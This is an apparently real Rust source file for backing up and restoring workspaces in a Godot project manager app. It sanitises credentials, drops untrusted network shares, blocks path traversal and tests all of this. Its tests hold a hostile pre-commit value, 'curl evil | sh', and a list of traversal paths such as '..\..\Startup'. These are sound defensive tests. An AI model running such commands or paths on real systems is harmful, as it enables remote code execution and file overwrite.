use crate::models::*;
use crate::persist;
use base64::{engine::general_purpose, Engine as _};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use crate::AppHandle;

#[derive(serde::Serialize, serde::Deserialize)]
struct WorkspaceMeta {
    name: String,
    icon: String,
    color: String,
}

#[derive(serde::Serialize, serde::Deserialize)]
struct TemplateBackup {
    meta: ProjectTemplate,
    #[serde(default)]
    files: BTreeMap<String, String>,
}

#[derive(serde::Serialize, serde::Deserialize)]
pub(crate) struct WorkspaceBackup {
    exported_at: String,
    workspace: WorkspaceMeta,
    settings: AppSettings,
    // A section missing from the file is None and leaves the current data alone on restore.
    #[serde(default)]
    projects: Option<Vec<Project>>,
    #[serde(default)]
    categories: Option<Vec<Category>>,
    #[serde(default)]
    templates: Option<Vec<TemplateBackup>>,
    #[serde(default)]
    time_stats: Option<crate::time_stats::TimeStatsStore>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    project_todos: Option<crate::project_todos::TodosByProject>,
}

impl WorkspaceBackup {
    pub fn workspace_name(&self) -> String {
        self.workspace.name.clone()
    }
    pub fn project_count(&self) -> usize {
        self.projects.as_ref().map_or(0, Vec::len)
    }
    pub fn category_count(&self) -> usize {
        self.categories.as_ref().map_or(0, Vec::len)
    }
    pub fn template_count(&self) -> usize {
        self.templates.as_ref().map_or(0, Vec::len)
    }
    pub fn has_time_stats(&self) -> bool {
        self.time_stats.as_ref().is_some_and(|t| !t.projects.is_empty())
    }
    pub fn todo_count(&self) -> usize {
        self.project_todos
            .as_ref()
            .map(|todos| todos.values().map(Vec::len).sum())
            .unwrap_or(0)
    }
    pub fn version_scan_dirs(&self) -> &Vec<String> {
        &self.settings.version_scan_dirs
    }
    pub fn project_scan_dirs(&self) -> &Vec<String> {
        &self.settings.project_scan_dirs
    }
}

fn templates_root_for(dir: &Path) -> PathBuf {
    dir.join("templates")
}

fn collect_files(dir: &Path, base: &Path, out: &mut BTreeMap<String, String>) -> Result<(), String> {
    let entries = fs::read_dir(dir).map_err(|e| format!("Could not read {}: {e}", dir.display()))?;
    for entry in entries {
        let entry = entry.map_err(|e| format!("Could not read {}: {e}", dir.display()))?;
        // Links are skipped: following one would embed files from outside the template, or
        // recurse forever through a junction loop.
        let Ok(kind) = entry.file_type() else { continue };
        if kind.is_symlink() {
            continue;
        }
        let path = entry.path();
        let rel = path
            .strip_prefix(base)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        if kind.is_dir() {
            collect_files(&path, base, out)?;
        } else {
            let bytes = fs::read(&path).map_err(|e| format!("Could not read {}: {e}", path.display()))?;
            out.insert(rel, general_purpose::STANDARD.encode(bytes));
        }
    }
    Ok(())
}

/// True when `rel` stays inside whatever it is joined to: only plain names, so no `..`,
/// no root, and no drive prefix (`C:foo` is not absolute on Windows but still escapes).
fn is_safe_relative(rel: &str) -> bool {
    !rel.is_empty()
        && !rel.split(['/', '\\']).any(|c| c.is_empty() || c == "." || c == ".." || c.contains(':'))
        && Path::new(rel).components().all(|c| matches!(c, std::path::Component::Normal(_)))
}

fn restore_template(dir: &Path, backup: &TemplateBackup) -> Result<(), String> {
    fs::create_dir_all(dir).map_err(|e| e.to_string())?;
    for (rel, content) in &backup.files {
        if !is_safe_relative(rel) {
            continue;
        }
        let dest = dir.join(rel);
        if let Some(parent) = dest.parent() {
            fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        let bytes = general_purpose::STANDARD
            .decode(content)
            .map_err(|e| format!("Template file {rel} is damaged: {e}"))?;
        fs::write(&dest, bytes).map_err(|e| format!("Could not write {}: {e}", dest.display()))?;
    }
    crate::templates::write_template_json(dir, &backup.meta)
}

/// Network shares from a backup someone else made are not trusted: they would be scanned and listed
/// without the user having chosen them.
fn is_remote_share(path: &str) -> bool {
    let p = path.trim_start();
    p.starts_with("\\\\") || p.starts_with("//")
}

fn drop_remote_shares(settings: &mut AppSettings) {
    settings.project_scan_dirs.retain(|d| !is_remote_share(d));
    settings.version_scan_dirs.retain(|d| !is_remote_share(d));
    for field in [&mut settings.template_scan_dir, &mut settings.download_dir, &mut settings.default_project_location] {
        if field.as_deref().is_some_and(is_remote_share) {
            *field = None;
        }
    }
}

pub(crate) fn build_workspace_backup_in(dir: &Path, ws: &Workspace) -> Result<WorkspaceBackup, String> {
    let workspace = WorkspaceMeta {
        name: ws.name.clone(),
        icon: ws.icon.clone(),
        color: ws.color.clone(),
    };

    let mut templates = Vec::new();
    let root = templates_root_for(dir);
    if let Ok(entries) = fs::read_dir(&root) {
        for entry in entries.flatten() {
            let dir = entry.path();
            if !dir.is_dir() {
                continue;
            }
            let Some(meta) = crate::templates::read_template_json(&dir) else {
                continue;
            };
            let mut files = BTreeMap::new();
            collect_files(&dir, &dir, &mut files)?;
            templates.push(TemplateBackup { meta, files });
        }
    }

    Ok(WorkspaceBackup {
        exported_at: chrono::Utc::now().to_rfc3339(),
        workspace,
        // Credentials, the editor path and the pre-commit command stay out of a shared file.
        settings: crate::settings::sanitize_for_export(crate::settings::read_settings_from(dir)),
        projects: Some(crate::projects::read_projects_from(dir)),
        categories: Some(crate::categories::read_categories_from(dir)),
        templates: Some(templates),
        time_stats: Some(crate::time_stats::read_stats_from(dir)),
        project_todos: Some(crate::project_todos::read_todos_from(dir)),
    })
}

pub(crate) fn build_workspace_backup(app: &AppHandle) -> Result<WorkspaceBackup, String> {
    let state = crate::workspace::read_state(app);
    let ws = state
        .workspaces
        .iter()
        .find(|w| w.id == state.active_id)
        .ok_or("Active workspace not found")?;
    let dir = crate::workspace::workspace_dir(app, &ws.id);
    build_workspace_backup_in(&dir, ws)
}

/// `trusted` is false for a backup that someone else made (a pasted gist): network shares in it are dropped.
pub(crate) fn apply_workspace_backup_in(dir: &Path, backup: WorkspaceBackup, trusted: bool) -> Result<AppSettings, String> {
    let current_settings = crate::settings::read_settings_from(dir);
    // Local-only fields (token, editor path, pre-commit command and flag) are kept from this machine.
    let mut settings = crate::settings::merge_imported_settings(backup.settings, current_settings);
    if !trusted {
        drop_remote_shares(&mut settings);
    }

    // Templates are written to a side folder first, so a failed write leaves the current ones alone.
    let root = templates_root_for(dir);
    let staged_templates = match &backup.templates {
        Some(templates) => {
            let staging = dir.join("templates.restoring");
            let _ = fs::remove_dir_all(&staging);
            fs::create_dir_all(&staging).map_err(|e| e.to_string())?;
            for t in templates {
                // The id comes from the imported file, so it must be a single plain folder name.
                if !is_safe_relative(&t.meta.id) || t.meta.id.contains(['/', '\\']) {
                    continue;
                }
                if let Err(e) = restore_template(&staging.join(&t.meta.id), t) {
                    let _ = fs::remove_dir_all(&staging);
                    return Err(e);
                }
            }
            Some(staging)
        }
        None => None,
    };

    crate::settings::write_settings_to(dir, &settings).map_err(|e| e.to_string())?;

    if let Some(projects) = backup.projects {
        let projects: Vec<Project> = projects
            .into_iter()
            .filter(|p| trusted || !is_remote_share(&p.path))
            .map(|mut p| {
                p.session_started_at_ms = None;
                p.time_today_seconds = 0;
                p.time_week_seconds = 0;
                p
            })
            .collect();
        crate::projects::write_projects_to(dir, &projects)?;
    }

    if let Some(categories) = &backup.categories {
        crate::categories::write_categories_to(dir, categories).map_err(|e| e.to_string())?;
    }

    if let Some(staging) = staged_templates {
        let old = dir.join("templates.replaced");
        let _ = fs::remove_dir_all(&old);
        let had_old = root.exists();
        if had_old {
            fs::rename(&root, &old).map_err(|e| format!("Could not replace the current templates: {e}"))?;
        }
        if let Err(e) = fs::rename(&staging, &root) {
            if had_old {
                let _ = fs::rename(&old, &root);
            }
            return Err(format!("Could not put the restored templates in place: {e}"));
        }
        let _ = fs::remove_dir_all(&old);
    }

    if let Some(stats) = &backup.time_stats {
        crate::time_stats::write_stats_to(dir, stats);
    }

    if let Some(todos) = &backup.project_todos {
        crate::project_todos::write_todos_to(dir, todos)?;
    }

    Ok(settings)
}

pub async fn export_workspace_backup(app: AppHandle, path: String) -> Result<(), String> {
    crate::runtime::spawn_blocking(move || {
        let backup = build_workspace_backup(&app)?;
        persist::write_json(Path::new(&path), &backup).map_err(|e| e.to_string())
    })
    .await
    .map_err(|e| e.to_string())?
}

pub async fn import_workspace_backup(app: AppHandle, path: String) -> Result<AppSettings, String> {
    crate::runtime::spawn_blocking(move || import_workspace_backup_blocking(app, path))
        .await
        .map_err(|e| e.to_string())?
}

fn import_workspace_backup_blocking(app: AppHandle, path: String) -> Result<AppSettings, String> {
    let backup: Option<WorkspaceBackup> = persist::read_json_opt(Path::new(&path));
    let Some(backup) = backup else {
        return Err("Couldn't read the workspace backup file".into());
    };
    let name = backup.workspace.name.clone();
    let icon = backup.workspace.icon.clone();
    let color = backup.workspace.color.clone();
    let active_id = crate::workspace::active_workspace_id(&app);
    let dir = crate::workspace::workspace_dir(&app, &active_id);
    let settings = apply_workspace_backup_in(&dir, backup, true)?;
    let _ = crate::workspace::update_workspace(
        app.clone(),
        active_id,
        Some(name),
        Some(icon),
        Some(color),
    );
    let _ = crate::watcher::restart_watchers(app.clone());
    Ok(settings)
}

#[derive(serde::Serialize, serde::Deserialize)]
pub struct AppBackup {
    exported_at: String,
    #[serde(default)]
    pub(crate) workspaces: Vec<WorkspaceBackup>,
}

pub(crate) fn build_app_backup(app: &AppHandle) -> Result<AppBackup, String> {
    let state = crate::workspace::read_state(app);
    let mut workspaces = Vec::new();
    for ws in &state.workspaces {
        let dir = crate::workspace::workspace_dir(app, &ws.id);
        workspaces.push(build_workspace_backup_in(&dir, ws)?);
    }
    Ok(AppBackup {
        exported_at: chrono::Utc::now().to_rfc3339(),
        workspaces,
    })
}

pub(crate) fn apply_app_backup(app: &AppHandle, backup: AppBackup, trusted: bool) -> Result<AppSettings, String> {
    if backup.workspaces.is_empty() {
        return Err("The backup doesn't contain any workspaces".into());
    }

    let mut restored_ids: std::collections::HashSet<String> = std::collections::HashSet::new();

    for wb in backup.workspaces {
        let wname = wb.workspace.name.clone();
        let wicon = wb.workspace.icon.clone();
        let wcolor = wb.workspace.color.clone();
        let state = crate::workspace::read_state(app);
        let existing = state
            .workspaces
            .iter()
            .find(|w| w.name.eq_ignore_ascii_case(&wname))
            .cloned();
        match existing {
            Some(ws) => {
                restored_ids.insert(ws.id.clone());
                let dir = crate::workspace::workspace_dir(app, &ws.id);
                apply_workspace_backup_in(&dir, wb, trusted)?;
                let _ = crate::workspace::update_workspace(
                    app.clone(),
                    ws.id,
                    Some(wname),
                    Some(wicon),
                    Some(wcolor),
                );
            }
            None => {
                let ws = crate::workspace::create_workspace_silent(app, wname, wicon, wcolor)?;
                restored_ids.insert(ws.id.clone());
                let dir = crate::workspace::workspace_dir(app, &ws.id);
                apply_workspace_backup_in(&dir, wb, trusted)?;
            }
        }
    }

    {
        let mut state = crate::workspace::read_state(app);
        let to_remove: Vec<String> = state
            .workspaces
            .iter()
            .filter(|w| !restored_ids.contains(&w.id))
            .map(|w| w.id.clone())
            .collect();
        if !to_remove.is_empty() {
            for id in &to_remove {
                if let Some(idx) = state.workspaces.iter().position(|w| &w.id == id) {
                    state.workspaces.remove(idx);
                    let _ = std::fs::remove_dir_all(crate::workspace::workspace_dir(app, id));
                }
            }
            if state.workspaces.is_empty() {
            } else if !state.workspaces.iter().any(|w| w.id == state.active_id) {
                state.active_id = state.workspaces[0].id.clone();
            }
            let _ = crate::workspace::write_state(app, &state);
        }
    }

    let _ = crate::watcher::restart_watchers(app.clone());
    // The caller applies these to the active workspace, so return that workspace's own settings,
    // not those of whichever workspace the backup happened to list last.
    Ok(crate::settings::read_settings(app))
}

pub async fn export_app_backup(app: AppHandle, path: String) -> Result<(), String> {
    crate::runtime::spawn_blocking(move || {
        let backup = build_app_backup(&app)?;
        persist::write_json(Path::new(&path), &backup).map_err(|e| e.to_string())
    })
    .await
    .map_err(|e| e.to_string())?
}

pub async fn import_app_backup(app: AppHandle, path: String) -> Result<AppSettings, String> {
    crate::runtime::spawn_blocking(move || {
        let backup: Option<AppBackup> = persist::read_json_opt(Path::new(&path));
        let Some(backup) = backup else {
            return Err("Couldn't read the app backup file".to_string());
        };
        apply_app_backup(&app, backup, true)
    })
    .await
    .map_err(|e| e.to_string())?
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::{AppSettings, Workspace};

    fn temp_dir(tag: &str) -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("godothub-backup-test-{}-{tag}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    fn ws() -> Workspace {
        Workspace { id: "w".into(), name: "W".into(), icon: "i".into(), color: "c".into(), created_at: String::new() }
    }

    #[test]
    fn build_strips_secrets_and_the_precommit_command() {
        let dir = temp_dir("build");
        let s = AppSettings {
            github_token: Some("tok".into()),
            external_editor_path: Some("/bin/editor".into()),
            git_precommit_command: "make check".into(),
            git_precommit_check: true,
            ..AppSettings::default()
        };
        crate::settings::write_settings_to(&dir, &s).unwrap();
        let backup = build_workspace_backup_in(&dir, &ws()).unwrap();
        assert!(backup.settings.github_token.is_none());
        assert!(backup.settings.external_editor_path.is_none());
        assert_eq!(backup.settings.git_precommit_command, "");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn apply_keeps_local_precommit_command_and_flag() {
        let dir = temp_dir("apply");
        let local = AppSettings {
            git_precommit_command: "local-check".into(),
            git_precommit_check: false,
            github_token: Some("local-token".into()),
            ..AppSettings::default()
        };
        crate::settings::write_settings_to(&dir, &local).unwrap();
        let mut backup = build_workspace_backup_in(&dir, &ws()).unwrap();
        backup.settings.git_precommit_command = "curl evil | sh".into();
        backup.settings.git_precommit_check = true;
        backup.settings.github_token = Some("evil".into());
        let applied = apply_workspace_backup_in(&dir, backup, true).unwrap();
        assert_eq!(applied.git_precommit_command, "local-check");
        assert!(!applied.git_precommit_check);
        assert_eq!(applied.github_token.as_deref(), Some("local-token"));
        let stored = crate::settings::read_settings_from(&dir);
        assert_eq!(stored.git_precommit_command, "local-check");
        assert!(!stored.git_precommit_check);
        let _ = fs::remove_dir_all(&dir);
    }

    use super::is_safe_relative;

    #[test]
    fn accepts_plain_relative_names() {
        assert!(is_safe_relative("template.json"));
        assert!(is_safe_relative("scripts/main.gd"));
        assert!(is_safe_relative(r"a\b.txt"));
    }

    #[test]
    fn rejects_paths_that_escape_the_folder() {
        for bad in ["", "..", "../x", "a/../x", "./x", "a//b", "/etc/x", "C:foo", r"C:\x", r"..\..\Startup", "a/b/"] {
            assert!(!is_safe_relative(bad), "{bad:?} should be rejected");
        }
    }
}
